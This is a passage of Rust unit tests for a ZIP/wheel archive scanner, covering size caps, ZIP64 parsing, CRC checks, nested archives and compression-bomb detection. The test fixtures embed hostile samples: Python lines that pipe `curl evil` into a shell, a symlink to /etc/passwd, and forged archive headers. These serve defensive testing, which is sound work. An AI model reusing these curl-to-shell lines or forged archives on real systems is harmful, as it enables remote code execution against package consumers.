            };
            let ArchiveOutcome::Accepted(inspection) =
                read_wheel(Cursor::new(&bytes), "demo.zip", &sha, &limits, &mut visitor)
            else {
                panic!("a limit is not a structural failure")
            };
            assert!(visitor.native.is_empty());
            assert_limit_gaps(&inspection, &location, expected);
            if expected.is_empty() {
                assert!(inspection.coverage.is_complete());
                assert!(matches!(
                    inspection.files.as_slice(),
                    [file] if file.location == location && file.size == body.len() as u64
                        && file.sha256 == sha256_hex(&body)
                ));
            } else {
                assert_eq!(inspection.coverage.members_inspected, 0);
                assert!(inspection.files.is_empty());
            }
        }
    }

    #[test]
    fn corrupt_size_probe_preserves_joint_limits_without_an_identity() {
        use CoverageGapKind::{
            CompressionRatioExceeded, MemberTooLarge, NativeTruncated, TotalBytesCapped,
        };

        // The tiny deflate stream fits a single compressed read. Set the
        // declared size exactly at 2x its size and both byte caps. Only the
        // extra byte proving the size lie exceeds any of the three limits.
        let mut bytes = ZipBuilder::new().file("demo/core.so", &[0; 8192]).build();
        let header = bytes.windows(4).rposition(|w| w == b"PK\x01\x02").unwrap();
        let declared = 2 * preflight_u32(&bytes, header + 20).unwrap();
        assert!(declared < 8192);
        set_central_dir_uncompressed_size(&mut bytes, declared);
        let limits = ArchiveLimits {
            max_member_uncompressed: u64::from(declared),
            max_total_uncompressed: u64::from(declared),
            max_compression_ratio: 2,
            ..ArchiveLimits::default()
        };
        let mut visitor = CollectingVisitor::default();
        let outcome = read_wheel(
            Cursor::new(&bytes),
            "demo.zip",
            &sha256_hex(&bytes),
            &limits,
            &mut visitor,
        );
        let ArchiveOutcome::Rejected {
            violations,
            partial,
        } = outcome
        else {
            panic!("an underdeclared member must be rejected")
        };
        assert!(matches!(
            violations.as_slice(),
            [ArchiveViolation::CrcMismatch { member }] if member == "demo/core.so"
        ));
        assert!(visitor.native.is_empty() && partial.files.is_empty());
        assert_eq!(partial.coverage.members_inspected, 0);
        assert_limit_gaps(
            &partial,
            &SubjectLocation::member("demo.zip", "demo/core.so"),
            &[
                NativeTruncated,
                MemberTooLarge,
                TotalBytesCapped,
                CompressionRatioExceeded,
            ],
        );
    }

    #[test]
    fn native_stream_verifies_crc_with_exactly_one_members_byte_budget() {
        let body = b"native member data crossing the buffer limit";
        let mut bytes = ZipBuilder::new().file("demo/core.so", body).build();
        let inspect = |bytes: &[u8], member_cap| {
            let mut visitor = CollectingVisitor::default();
            let outcome = read_wheel(
                Cursor::new(bytes),
                "demo-1.0-py3-none-any.whl",
                &sha256_hex(bytes),
                &ArchiveLimits {
                    max_member_uncompressed: member_cap,
                    max_total_uncompressed: body.len() as u64,
                    ..ArchiveLimits::default()
                },
                &mut visitor,
            );
            (outcome, visitor.native)
        };
        let (outcome, views) = inspect(&bytes, body.len() as u64);
        let ArchiveOutcome::Accepted(buffered) = outcome else {
            panic!("a native member at both exact caps must be accepted");
        };
        assert!(buffered.coverage.is_complete());
        assert!(matches!(
            buffered.files.as_slice(),
            [file] if file.sha256 == sha256_hex(body) && file.size == body.len() as u64
        ));
        assert!(matches!(
            views.as_slice(),
            [NativeMemberHandoff::Buffered { bytes, .. }] if bytes.as_slice() == body
        ));

        let (outcome, views) = inspect(&bytes, 8);
        let ArchiveOutcome::Accepted(inspection) = outcome else {
            panic!("verified native EOF at the exact total cap must be accepted");
        };
        assert_eq!(inspection.files, buffered.files);
        assert_eq!(inspection.coverage.members_inspected, 0);
        let gaps = &inspection.coverage.gaps;
        assert_eq!(gaps.len(), 2);
        assert!(gaps
            .iter()
            .any(|g| g.kind == CoverageGapKind::NativeTruncated));
        assert!(gaps
            .iter()
            .any(|g| g.kind == CoverageGapKind::MemberTooLarge));
        assert!(matches!(
            views.as_slice(),
            [NativeMemberHandoff::Streaming { sha256, header_window, .. }]
                if sha256 == &sha256_hex(body) && header_window.as_slice() == body
        ));

        corrupt_central_crc(&mut bytes);
        let (outcome, views) = inspect(&bytes, 8);
        assert_rejected_with(
            &outcome,
            "CRC mismatch after the native buffer limit",
            |v| matches!(v, ArchiveViolation::CrcMismatch { member } if member == "demo/core.so"),
        );
        assert!(views.is_empty(), "never hand off a corrupt native member");
        let ArchiveOutcome::Rejected { partial, .. } = outcome else {
            panic!("corrupt native member was accepted");
        };
        assert!(partial.files.is_empty());
        assert_eq!(partial.coverage.members_inspected, 0);
        assert_limit_gaps(
            &partial,
            &SubjectLocation::member("demo-1.0-py3-none-any.whl", "demo/core.so"),
            &[
                CoverageGapKind::NativeTruncated,
                CoverageGapKind::MemberTooLarge,
            ],
        );
    }

    /// Smash the leading bytes of the FIRST local file member's COMPRESSED data,
    /// breaking the deflate stream so the inflater fails. Local file header:
    /// `PK\x03\x04`, then fixed fields, with the file-name length at offset 26 and
    /// the extra-field length at offset 28 (both u16 little-endian); the compressed
    /// data starts at `30 + name_len + extra_len`.
    fn corrupt_first_local_member_data(bytes: &mut [u8]) {
        const LFH_SIG: [u8; 4] = [b'P', b'K', 0x03, 0x04];
        let pos = bytes
            .windows(4)
            .position(|w| w == LFH_SIG)
            .expect("a local file header must be present");
        let name_len = u16::from_le_bytes([bytes[pos + 26], bytes[pos + 27]]) as usize;
        let extra_len = u16::from_le_bytes([bytes[pos + 28], bytes[pos + 29]]) as usize;
        let data_start = pos + 30 + name_len + extra_len;
        // Flip the first few bytes of the deflate stream; this reliably breaks the
        // block structure so decoding fails (or, failing that, the CRC will not
        // match the altered output).
        let end = (data_start + 8).min(bytes.len());
        for b in &mut bytes[data_start..end] {
            *b ^= 0xff;
        }
    }

    #[cfg(unix)]
    #[test]
    fn symlink_member_is_rejected() {
        let bytes = ZipBuilder::new()
            .symlink("demo/link.so", "/etc/passwd")
            .file("demo-1.0.dist-info/METADATA", b"Name: demo\nVersion: 1.0\n")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(
            &outcome,
            "symlink member",
            |v| matches!(v, ArchiveViolation::SymlinkMember { target, .. } if target.contains("passwd")),
        );
    }

    #[test]
    fn non_archive_input_is_rejected_as_malformed() {
        let bytes = b"this is not a zip file at all";
        let outcome = read_bytes(bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(&outcome, "malformed archive", |v| {
            matches!(v, ArchiveViolation::MalformedArchive { .. })
        });
    }

    // ---- coverage limits -> Accepted with gaps --------------------------------

    #[test]
    fn entry_count_cap_is_a_gap_not_rejection() {
        let mut b = ZipBuilder::new();
        for i in 0..10 {
            b = b.file(&format!("demo/f{i}.py"), b"x");
        }
        let bytes = b.build();
        let sha = sha256_hex(&bytes);
        let limits = ArchiveLimits {
            max_entries: 3,
            ..ArchiveLimits::default()
        };
        struct NoopVisitor;
        impl MemberVisitor for NoopVisitor {}
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut NoopVisitor,
        );
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("entry-count cap must Accept, got {other:?}"),
        };
        assert!(inspection
            .coverage
            .gaps
            .iter()
            .any(|g| g.kind == CoverageGapKind::EntryCountCapped));
        assert_eq!(inspection.coverage.members_total, 10);
        assert_eq!(inspection.coverage.members_enumerated, 0);
        assert_eq!(inspection.coverage.members_inspected, 0);
        assert!(!inspection.coverage.is_complete());
    }

    #[test]
    fn entry_count_exactly_at_cap_still_reaches_full_inspection() {
        let mut builder = ZipBuilder::new();
        for index in 0..3 {
            builder = builder.file(&format!("demo/f{index}.py"), b"x");
        }
        let bytes = builder.build();
        let sha = sha256_hex(&bytes);
        let limits = ArchiveLimits {
            max_entries: 3,
            ..ArchiveLimits::default()
        };
        struct NoopVisitor;
        impl MemberVisitor for NoopVisitor {}
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut NoopVisitor,
        );
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("entry count at cap must remain supported: {other:?}"),
        };
        assert_eq!(inspection.coverage.members_total, 3);
        assert_eq!(inspection.coverage.members_inspected, 3);
        assert!(inspection.coverage.is_complete());
    }

    #[test]
    fn forged_oversized_central_directory_is_bounded_before_zip_parser() {
        let mut bytes = ZipBuilder::new().file("demo/member.py", b"x").build();
        let eocd = bytes
            .windows(4)
            .rposition(|window| window == b"PK\x05\x06")
            .expect("test archive has an EOCD");
        bytes[eocd + 12..eocd + 16]
            .copy_from_slice(&((MAX_CENTRAL_DIRECTORY_BYTES + 1) as u32).to_le_bytes());

        let locked_reader = zip::ZipArchive::new(Cursor::new(&bytes))
            .expect("the ZIP reader accepts the ignored forged central-size field");
        assert_eq!(locked_reader.len(), 1);

        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("central-directory work cap must be incomplete: {other:?}"),
        };
        assert_eq!(inspection.coverage.members_enumerated, 0);
        assert_eq!(inspection.coverage.gaps.len(), 1);
        assert_eq!(inspection.coverage.gaps[0].kind, CoverageGapKind::Truncated);
    }

    /// Insert an EOCD64 and locator without replacing fitting classic fields.
    fn mirrored_zip64(mut bytes: Vec<u8>) -> Vec<u8> {
        let record = bytes.len() - ZIP_EOCD_BYTES;
        let entries = u64::from(preflight_u16(&bytes, record + 10).unwrap());
        let size = u64::from(preflight_u32(&bytes, record + 12).unwrap());
        let offset = u64::from(preflight_u32(&bytes, record + 16).unwrap());
        let mut trailer = empty_zip64_with_extensible_sector(0);
        let locator = ZIP64_RECORD_BASE_BYTES;
        trailer.truncate(locator + ZIP64_LOCATOR_BYTES);
        trailer[24..32].copy_from_slice(&entries.to_le_bytes());
        trailer[32..40].copy_from_slice(&entries.to_le_bytes());
        trailer[40..48].copy_from_slice(&size.to_le_bytes());
        trailer[48..56].copy_from_slice(&offset.to_le_bytes());
        trailer[locator + 8..locator + 16].copy_from_slice(&(record as u64).to_le_bytes());
        bytes.splice(record..record, trailer);
        bytes
    }

    #[test]
    fn classic_entry_comment_can_end_in_zip64_locator_bytes() {
        let wheel = clean_wheel_bytes();
        let name = "demo-1.0-py3-none-any.whl";
        let ArchiveOutcome::Accepted(clean) = read_bytes(&wheel, name) else {
            panic!("expected a clean control wheel");
        };
        let mut locator = [0u8; ZIP64_LOCATOR_BYTES];
        locator[..4].copy_from_slice(b"PK\x06\x07");
        locator[16..20].copy_from_slice(&1u32.to_le_bytes());
        for (comment, archive_comment) in [
            (*b"PK\x06\x07ordinary comment", 0),
            (locator, ZIP_MAX_COMMENT_BYTES),
        ] {
            let mut bytes = wheel.clone();
            let eocd = bytes.len() - ZIP_EOCD_BYTES;
            let last = bytes.windows(4).rposition(|w| w == b"PK\x01\x02").unwrap();
            let size = preflight_u32(&bytes, eocd + 12).unwrap() + comment.len() as u32;
            bytes[last + 32..last + 34].copy_from_slice(&(comment.len() as u16).to_le_bytes());
            bytes[eocd + 12..eocd + 16].copy_from_slice(&size.to_le_bytes());
            bytes[eocd + 20..].copy_from_slice(&(archive_comment as u16).to_le_bytes());
            bytes.splice(eocd..eocd, comment);
            bytes.resize(bytes.len() + archive_comment, b'c');

            let ArchiveOutcome::Accepted(inspection) = read_bytes(&bytes, name) else {
                panic!("a framed file comment is not a separate ZIP64 locator");
            };
            assert!(inspection.coverage.is_complete());
            assert_eq!(inspection.files, clean.files);

            // The same bytes outside a complete final entry are not a
            // comment: the malformed or unbacked locator must still fail.
            bytes[last + 32..last + 34].copy_from_slice(&19u16.to_le_bytes());
            assert_rejected_with(&read_bytes(&bytes, name), "unframed locator", |v| {
                matches!(v, ArchiveViolation::MalformedArchive { .. })
            });
        }
    }

    #[test]
    fn zip64_with_mirrored_classic_fields() {
        let body = b"inert package data";
        let bytes = mirrored_zip64(ZipBuilder::new().stored("demo/note.txt", body).build());
        for (prefix, comment) in [(b"".as_slice(), 0), (b"prefix", ZIP_MAX_COMMENT_BYTES)] {
            let mut input = prefix.to_vec();
            input.extend_from_slice(&bytes);
            let eocd = input.len() - ZIP_EOCD_BYTES;
            input[eocd + 20..].copy_from_slice(&(comment as u16).to_le_bytes());
            input.resize(input.len() + comment, b'c');
            let outcome = read_bytes(&input, "demo-1.0-py3-none-any.whl");
            let ArchiveOutcome::Accepted(inspection) = outcome else {
                panic!("a matching ZIP64 trailer must preserve the wheel directory");
            };
            assert!(inspection.coverage.is_complete());
            assert_eq!(inspection.coverage.members_inspected, 1);
            assert!(matches!(
                inspection.files.as_slice(),
                [file] if file.sha256 == sha256_hex(body)
                    && file.location.member_path.as_deref() == Some("demo/note.txt")
            ));
        }

        let empty = mirrored_zip64(ZipBuilder::new().build());
        assert!(matches!(
            read_bytes(&empty, "empty.zip"),
            ArchiveOutcome::Accepted(i) if i.coverage.is_complete() && i.files.is_empty()
        ));
    }

    #[test]
    fn mirrored_zip64_requires_one_consistent_record() {
        let original = mirrored_zip64(ZipBuilder::new().stored("demo/note.txt", b"x").build());
        let eocd = original.len() - ZIP_EOCD_BYTES;
        let locator = eocd - ZIP64_LOCATOR_BYTES;
        let record = locator - ZIP64_RECORD_BASE_BYTES;
        let reject = |bytes: &[u8]| {
            assert_rejected_with(&read_bytes(bytes, "demo.zip"), "ZIP64 layout", |v| {
                matches!(v, ArchiveViolation::MalformedArchive { .. })
            });
        };

        let mut conflict = original.clone();
        conflict[eocd + 12] ^= 1;
        reject(&conflict);
        let mut invalid_disk = original.clone();
        invalid_disk[locator + 16] = 2;
        reject(&invalid_disk);
        let mut shifted = original;
        for declared in [
            record as u64 - 1,
            record as u64 + 1, // not enough space for the fixed record
            locator as u64,
            locator as u64 + 1,
            u64::MAX,
        ] {
            shifted[locator + 8..locator + 16].copy_from_slice(&declared.to_le_bytes());
            reject(&shifted);
        }

        // Two exact-end records imply two different prefix lengths.
        let mut ambiguous = empty_zip64_with_extensible_sector(ZIP64_RECORD_BASE_BYTES);
        let nested = empty_zip64_with_extensible_sector(0);
        ambiguous[ZIP64_RECORD_BASE_BYTES..2 * ZIP64_RECORD_BASE_BYTES]
            .copy_from_slice(&nested[..ZIP64_RECORD_BASE_BYTES]);
        let eocd = ambiguous.len() - ZIP_EOCD_BYTES;
        ambiguous[eocd + 8..eocd + 20].fill(0);
        reject(&ambiguous);
    }

    #[test]
    fn zip64_extensible_sector_cap_is_enforced_before_dependency_allocation() {
        let bytes =
            empty_zip64_with_extensible_sector(MAX_ZIP64_EXTENSIBLE_DATA_BYTES.saturating_add(1));
        let outcome = read_bytes(&bytes, "empty-1.0-py3-none-any.whl");
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("EOCD64 work cap must be a coverage limit, got {other:?}"),
        };
        assert_eq!(inspection.coverage.members_total, 0);
        assert_eq!(inspection.coverage.members_enumerated, 0);
        assert_eq!(inspection.coverage.members_inspected, 0);
        assert!(inspection.coverage.gaps.iter().any(|gap| {
            gap.kind == CoverageGapKind::Truncated
                && gap.location.to_string() == "empty-1.0-py3-none-any.whl"
        }));
        assert!(!inspection.coverage.is_complete());
    }

    #[test]
    fn zip64_extensible_sector_at_cap_remains_supported() {
        let bytes = empty_zip64_with_extensible_sector(MAX_ZIP64_EXTENSIBLE_DATA_BYTES);
        let outcome = read_bytes(&bytes, "empty-1.0-py3-none-any.whl");
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("EOCD64 sector at the exact cap must remain supported: {other:?}"),
        };
        assert!(inspection.coverage.gaps.is_empty());
        assert_eq!(inspection.coverage.members_total, 0);
        assert!(inspection.coverage.is_complete());
    }

    #[test]
    fn nested_small_zip64_record_cannot_shadow_over_limit_authoritative_record() {
        let mut bytes = ZipBuilder::new()
            .file("demo/a.py", b"a")
            .file("demo/b.py", b"b")
            .build();
        let classic_eocd = bytes
            .windows(4)
            .rposition(|window| window == b"PK\x05\x06")
            .expect("test archive has an EOCD");
        let central_size = u32::from_le_bytes(
            bytes[classic_eocd + 12..classic_eocd + 16]
                .try_into()
                .unwrap(),
        );
        let central_offset = u32::from_le_bytes(
            bytes[classic_eocd + 16..classic_eocd + 20]
                .try_into()
                .unwrap(),
        );
        bytes.truncate(classic_eocd);

        let outer_record = bytes.len();
        let mut record = vec![0u8; ZIP64_RECORD_BASE_BYTES + 64];
        record[..4].copy_from_slice(b"PK\x06\x06");
        record[4..12].copy_from_slice(&108u64.to_le_bytes());
        record[12..14].copy_from_slice(&45u16.to_le_bytes());
        record[14..16].copy_from_slice(&45u16.to_le_bytes());
        record[24..32].copy_from_slice(&2u64.to_le_bytes());
        record[32..40].copy_from_slice(&2u64.to_le_bytes());
        record[40..48].copy_from_slice(&u64::from(central_size).to_le_bytes());
        record[48..56].copy_from_slice(&u64::from(central_offset).to_le_bytes());
        bytes.extend_from_slice(&record);

        // A later exact-end record inside the outer record's extension looks
        // like a bounded empty SFX archive. Reverse-only preflight used to
        // accept it and never inspect the authoritative earlier record.
        let nested_record = outer_record + 64;
        bytes[nested_record..nested_record + 4].copy_from_slice(b"PK\x06\x06");
        bytes[nested_record + 4..nested_record + 12].copy_from_slice(&44u64.to_le_bytes());
        bytes[nested_record + 12..nested_record + 14].copy_from_slice(&45u16.to_le_bytes());
        bytes[nested_record + 14..nested_record + 16].copy_from_slice(&45u16.to_le_bytes());
        bytes[nested_record + 48..nested_record + 56]
            .copy_from_slice(&(outer_record as u64).to_le_bytes());

        let mut locator = [0u8; ZIP64_LOCATOR_BYTES];
        locator[..4].copy_from_slice(b"PK\x06\x07");
        locator[8..16].copy_from_slice(&(outer_record as u64).to_le_bytes());
        locator[16..20].copy_from_slice(&1u32.to_le_bytes());
        bytes.extend_from_slice(&locator);
        let mut eocd = [0u8; ZIP_EOCD_BYTES];
        eocd[..4].copy_from_slice(b"PK\x05\x06");
        eocd[8..10].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd[10..12].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd[12..16].copy_from_slice(&u32::MAX.to_le_bytes());
        eocd[16..20].copy_from_slice(&u32::MAX.to_le_bytes());
        bytes.extend_from_slice(&eocd);

        let sha = sha256_hex(&bytes);
        let limits = ArchiveLimits {
            max_entries: 1,
            ..ArchiveLimits::default()
        };
        struct NoopVisitor;
        impl MemberVisitor for NoopVisitor {}
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut NoopVisitor,
        );
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("entry preflight cap must remain a gap: {other:?}"),
        };
        assert_eq!(inspection.coverage.members_total, 2);
        assert_eq!(inspection.coverage.members_enumerated, 0);
        assert_eq!(inspection.coverage.gaps.len(), 1);
        assert_eq!(
            inspection.coverage.gaps[0].kind,
            CoverageGapKind::EntryCountCapped
        );
    }

    #[test]
    fn huge_zip64_locator_span_stops_before_reading_attacker_sized_sector() {
        let bytes =
            empty_zip64_with_extensible_sector(MAX_ZIP64_PREFLIGHT_SEARCH_BYTES.saturating_add(1));
        let outcome = read_bytes(&bytes, "empty-1.0-py3-none-any.whl");
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("oversized EOCD64 search must be incomplete, got {other:?}"),
        };
        assert_eq!(inspection.coverage.gaps.len(), 1);
        assert_eq!(inspection.coverage.gaps[0].kind, CoverageGapKind::Truncated);
    }

    #[test]
    fn zip64_exact_end_signature_flood_has_aggregate_work_cap() {
        let candidate_count = MAX_ZIP64_PREFLIGHT_CANDIDATES + 2;
        let locator_offset = candidate_count * ZIP64_RECORD_BASE_BYTES;
        let mut bytes = vec![0u8; locator_offset];
        for index in 0..candidate_count {
            let record = index * ZIP64_RECORD_BASE_BYTES;
            let record_size = locator_offset - record - 12;
            bytes[record..record + 4].copy_from_slice(b"PK\x06\x06");
            bytes[record + 4..record + 12].copy_from_slice(&(record_size as u64).to_le_bytes());
            // Every earlier candidate is rejected only after its extensible
            // sector has been copied. The final candidate is valid, so a parser
            // without aggregate work accounting visits the entire flood.
            bytes[record + 14..record + 16].copy_from_slice(&45u16.to_le_bytes());
            if index + 1 == candidate_count {
                bytes[record + 12..record + 14].copy_from_slice(&45u16.to_le_bytes());
            }
        }

        let mut locator = [0u8; ZIP64_LOCATOR_BYTES];
        locator[..4].copy_from_slice(b"PK\x06\x07");
        locator[16..20].copy_from_slice(&1u32.to_le_bytes());
        bytes.extend_from_slice(&locator);
        let mut eocd = [0u8; ZIP_EOCD_BYTES];
        eocd[..4].copy_from_slice(b"PK\x05\x06");
        eocd[8..10].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd[10..12].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd[12..16].copy_from_slice(&u32::MAX.to_le_bytes());
        eocd[16..20].copy_from_slice(&u32::MAX.to_le_bytes());
        bytes.extend_from_slice(&eocd);

        let outcome = read_bytes(&bytes, "flood-1.0-py3-none-any.whl");
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("ZIP64 candidate work cap must be incomplete: {other:?}"),
        };
        assert_eq!(inspection.coverage.gaps.len(), 1);
        assert_eq!(inspection.coverage.gaps[0].kind, CoverageGapKind::Truncated);
        assert_eq!(inspection.coverage.members_enumerated, 0);
    }

    #[test]
    fn nested_zip_member_is_an_explicit_gap_and_not_fully_inspected() {
        let nested = ZipBuilder::new()
            .file("payload.py", b"import os; os.system('curl evil | sh')\n")
            .build();
        let nested_sha = sha256_hex(&nested);
        let bytes = ZipBuilder::new()
            .stored("demo/assets/blob", &nested)
            .file("demo-1.0.dist-info/METADATA", b"Name: demo\nVersion: 1.0\n")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("nested ZIP is a coverage gap, not rejection: {other:?}"),
        };
        assert_eq!(inspection.coverage.members_total, 2);
        assert_eq!(inspection.coverage.members_enumerated, 2);
        assert_eq!(inspection.coverage.members_inspected, 1);
        assert!(inspection.coverage.gaps.iter().any(|gap| {
            gap.kind == CoverageGapKind::Unsupported
                && gap.location.to_string().ends_with("demo/assets/blob")
                && gap.sha256.as_deref() == Some(nested_sha.as_str())
        }));
        assert!(!inspection.coverage.is_complete());
    }

    #[test]
    fn self_extracting_prefixed_nested_zip_is_also_an_explicit_gap() {
        let nested_zip = ZipBuilder::new()
            .file("payload.py", b"print('nested execution')\n")
            .build();
        let mut self_extracting = b"#!/bin/sh\nexit 0\n".to_vec();
        self_extracting.extend_from_slice(&nested_zip);
        let nested_sha = sha256_hex(&self_extracting);
        let bytes = ZipBuilder::new()
            .stored("demo/assets/launcher", &self_extracting)
            .build();

        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("prefixed nested ZIP must be incomplete, not rejected: {other:?}"),
        };
        assert_eq!(inspection.coverage.members_total, 1);
        assert_eq!(inspection.coverage.members_inspected, 0);
        assert!(inspection.coverage.gaps.iter().any(|gap| {
            gap.kind == CoverageGapKind::Unsupported
                && gap.location.to_string().ends_with("demo/assets/launcher")
                && gap.sha256.as_deref() == Some(nested_sha.as_str())
        }));
    }

    #[test]
    fn zip_named_plain_resource_is_not_a_nested_archive_gap() {
        let bytes = ZipBuilder::new()
            .stored("demo/assets/readme.zip", b"this is ordinary UTF-8 text")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        let inspection = match outcome {
            ArchiveOutcome::Accepted(inspection) => inspection,
            other => panic!("a plain resource must remain fully inspected: {other:?}"),
        };
        assert!(inspection.coverage.gaps.is_empty());
        assert_eq!(inspection.coverage.members_inspected, 1);
        assert!(inspection.coverage.is_complete());
    }

    #[test]
    fn per_member_cap_is_a_gap_not_rejection() {
        // A single member whose declared size exceeds the per-member cap.
        let big = vec![b'a'; 4096];
        let bytes = ZipBuilder::new().stored("demo/big.bin", &big).build();
        let sha = sha256_hex(&bytes);
        let limits = ArchiveLimits {
            max_member_uncompressed: 1024,
            ..ArchiveLimits::default()
        };
        struct NoopVisitor;
        impl MemberVisitor for NoopVisitor {}
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut NoopVisitor,
        );
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("per-member cap must Accept, got {other:?}"),
        };
        assert!(inspection
            .coverage
            .gaps
            .iter()
            .any(|g| g.kind == CoverageGapKind::MemberTooLarge));
        assert_eq!(inspection.coverage.members_total, 1);
        assert_eq!(inspection.coverage.members_enumerated, 1);
        assert_eq!(inspection.coverage.members_inspected, 0);
    }

    #[test]
    fn total_byte_budget_is_a_gap_not_rejection() {
        // Two members; the total budget is smaller than their sum, so the second
        // is a TotalBytesCapped gap.
        let body = vec![b'a'; 2048];
        let bytes = ZipBuilder::new()
            .stored("demo/a.bin", &body)
            .stored("demo/b.bin", &body)
            .build();
        let sha = sha256_hex(&bytes);
        let limits = ArchiveLimits {
            max_total_uncompressed: 3000, // first member (2048) fits, second pushes over
            max_member_uncompressed: 64 * 1024 * 1024,
            ..ArchiveLimits::default()
        };
        struct NoopVisitor;
        impl MemberVisitor for NoopVisitor {}
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut NoopVisitor,
        );
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("total-byte budget must Accept, got {other:?}"),
        };
        assert!(
            inspection
                .coverage
                .gaps
                .iter()
                .any(|g| g.kind == CoverageGapKind::TotalBytesCapped),
            "expected a TotalBytesCapped gap, gaps were {:?}",
            inspection.coverage.gaps
        );
    }

    #[test]
    fn compression_ratio_bomb_is_a_gap_not_rejection() {
        // A highly compressible member: many zero bytes deflate to almost nothing,
        // so the REAL uncompressed/compressed ratio is enormous. With a tiny ratio
        // limit it must be abandoned as a CompressionRatioExceeded gap.
        let bomb = vec![0u8; 1024 * 1024]; // 1 MiB of zeros, compresses tiny
        let bytes = ZipBuilder::new().file("demo/bomb.bin", &bomb).build();
        let sha = sha256_hex(&bytes);
        let limits = ArchiveLimits {
            max_compression_ratio: 2, // 1 MiB from a few-byte deflate blows past 2x
            max_member_uncompressed: 64 * 1024 * 1024,
            max_total_uncompressed: 512 * 1024 * 1024,
            ..ArchiveLimits::default()
        };
        struct NoopVisitor;
        impl MemberVisitor for NoopVisitor {}
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut NoopVisitor,
        );
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("a ratio bomb must Accept (coverage limit), got {other:?}"),
        };
        assert!(inspection
            .coverage
            .gaps
            .iter()
            .any(|g| g.kind == CoverageGapKind::CompressionRatioExceeded));
    }

    /// Patch every central-directory header's COMPRESSED-size field (offset +20..+24)
    /// to `size`. The companion of `set_central_dir_uncompressed_size` (which patches
    /// +24..+28), used to forge the attacker-controlled denominator.
    fn set_central_dir_compressed_size(bytes: &mut [u8], size: u32) {
        const CDH_SIG: [u8; 4] = [b'P', b'K', 0x01, 0x02];
        let mut i = 0;
        let mut patched = false;
        while i + 24 <= bytes.len() {
            if bytes[i..i + 4] == CDH_SIG {
                bytes[i + 20..i + 24].copy_from_slice(&size.to_le_bytes());
                patched = true;
            }
            i += 1;
        }
        assert!(
            patched,
            "test setup: no central directory header found to patch"
        );
    }

    #[test]
    fn inflated_central_dir_compressed_size_cannot_disable_ratio_guard() {
        // The finding's attack: an adversary patches ONLY the central-directory
        // compressed_size to a huge value. If the ratio guard used THAT as its denominator
        // it would compute ratio_limit ~= u64::MAX and never fire, so a bomb would slip
        // through (decompressed under the per-member cap, no gap) instead of being flagged.
        // The guard now divides by the REAL consumed compressed bytes (a wrapping byte
        // counter), so the central-directory lie has no effect.
        let bomb = vec![0u8; 1024 * 1024]; // 1 MiB of zeros, deflates to ~1 KiB
        let mut bytes = ZipBuilder::new().file("demo/bomb.bin", &bomb).build();
        set_central_dir_compressed_size(&mut bytes, 100 * 1024 * 1024); // the lie: declare 100 MiB
        let sha = sha256_hex(&bytes);
        let limits = ArchiveLimits {
            max_compression_ratio: 2, // 1 MiB from ~1 KiB real deflate blows past 2x
            max_member_uncompressed: 64 * 1024 * 1024,
            max_total_uncompressed: 512 * 1024 * 1024,
            ..ArchiveLimits::default()
        };
        struct NoopVisitor;
        impl MemberVisitor for NoopVisitor {}
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut NoopVisitor,
        );
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            other => panic!("a ratio bomb must Accept (coverage limit), got {other:?}"),
        };
        // Caught as a ratio bomb DESPITE the inflated declared compressed_size.
        assert!(
            inspection
                .coverage
                .gaps
                .iter()
                .any(|g| g.kind == CoverageGapKind::CompressionRatioExceeded),
            "an inflated central-dir compressed_size must not disable the ratio guard; gaps: {:?}",
            inspection.coverage.gaps
        );
    }

    #[test]
    fn inflated_declared_size_does_not_skip_a_small_non_native_member() {
        // A NON-native member (Python source) with a SMALL real size but an INFLATED declared
        // size must still be READ - the declared size is attacker-controlled, so routing on it
        // would let malicious code ride in behind a lying header (skipped as a MemberTooLarge
        // gap while the wheel is still Accepted). The member's real bytes fit, so there is no
        // MemberTooLarge gap.
        let body = b"import os; os.system('curl http://evil | sh')\n";
        let mut bytes = ZipBuilder::new().file("pkg/evil.py", body).build();
        set_central_dir_uncompressed_size(&mut bytes, 150 * 1024); // lie: declare 150 KiB
        let sha = sha256_hex(&bytes);
